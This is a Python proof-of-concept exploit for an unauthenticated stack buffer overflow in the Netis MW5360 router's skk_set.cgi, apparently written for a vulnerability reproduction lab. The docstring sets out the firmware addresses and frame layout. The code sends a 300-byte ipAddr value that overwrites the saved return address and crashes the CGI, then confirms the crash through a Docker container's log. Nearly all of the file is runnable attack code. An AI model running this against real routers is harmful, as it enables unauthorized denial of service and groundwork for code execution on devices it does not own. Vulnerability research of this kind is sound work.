#!/usr/bin/env python3
"""VULN-mw5360-06 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
portfw_check() via the skk_set.cgi `ipAddr` form value (CWE-121).

netis.cgi dispatches skk_set.cgi to skk_set (0x419790) -> loop_set (0x4193b4)
over the 68-entry CGI_SET_FUNC_MAP (0x43b2a0, 20-byte entries
{char *name; int (*handler)(); ...}).  For every entry whose `name` appears in
the parsed request the table's handler is called with (params, name).

The `portFwList` entry (0x43b2a0 + 22*20) resolves to portfw_check (0x418400).
portfw_check builds one string in a 0x80-byte stack buffer at $fp+0x54 without
any length check:

    get_form_value(params, "ipAddr") -> strcpy($fp+0x54, value)     0x4184dc
    get_form_value(params, "proto")  -> strcpy($fp+0x54+strlen, val) 0x418520
    get_form_value(params, "extPort")-> strcpy($fp+0x54+strlen, val) 0x418564
    get_form_value(params, "intPort")-> strcpy($fp+0x54+strlen, val) 0x4185a8
    get_form_value(params, "comment")-> strcpy($fp+0x54+strlen,   0x418604
                                              Base64decode(comment))

$fp+0x54 + 0x80 = $fp+0xd4 (second scratch buffer), and the saved $ra of
portfw_check lives at $fp+0x17c (frame is 0x180 bytes) — only 0x128 = 296
bytes from the start of the first buffer.  A 300-byte `ipAddr` therefore
overwrites the saved $ra (and the frame's saved $fp) with attacker bytes
(0x41414141) and the process dies: the binary's segv_handler prints
"./skk_set.cgi(segv_handler+0x40)[0x4071d0]" into /var/log/boa.log, and the
crashed CGI leaves the global apmib lock file behind so the next request gets
["LOCK"].

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: a short ipAddr ("1.2.3.4") returns ["SUCCESS"] and adds no
     segv_handler entry to boa.log;
  4. trigger: ipAddr = 300 bytes of 'A' does NOT return ["SUCCESS"] (the CGI
     dies before it can print the success marker: HTTP 200 + empty body);
  5. trigger: boa.log gains a "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" line;
  6. post-crash state: the next ordinary skk_set.cgi request returns ["LOCK"]
     (the dead CGI's lock file is left behind);
  7. boa itself is still alive (GET /login.html -> 200).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port.  That is a lab-only observation helper; on a real
device the segfault is the same.

Usage:
    python3 poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
OVERSIZE_LEN = 300
CONTROL_IP = "1.2.3.4"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def skk_set_post(base, ip_addr, timeout=10):
    """POST the portFwList=add request; `ip_addr` goes into the 0x80-byte buffer."""
    params = {
        "mode_name": "skk_set",
        "app": "virtual",
        "wl_link": "0",
        "portFwList": "add",
        "portFwList_set": "add",
        "ipAddr": ip_addr,
        "proto": "1",
        "extPort": "80",
        "intPort": "80",
        "comment": base64.b64encode(b"test").decode(),
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short ipAddr -> SUCCESS, no crash ----------------------
    st, body = skk_set_post(base, CONTROL_IP)
    checks.add("control: ipAddr=1.2.3.4 -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short ipAddr adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: 300-byte ipAddr overflows the 0x80 stack buffer ----------
    payload = "A" * OVERSIZE_LEN
    st, body = skk_set_post(base, payload)
    checks.add("trigger: ipAddr=300 bytes does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger evidence: segv_handler line in boa.log -------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join(log2.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2,
               f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 6. post-crash state: the dead CGI left the global lock behind -------
    st, body = skk_set_post(base, "9.9.9.9")
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:80]!r}")

    # --- 7. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi portFwList=add ipAddr=<300 bytes> "
          "crashed netis.cgi: HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; "
          f"control ipAddr=1.2.3.4 -> [\"SUCCESS\"] and no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
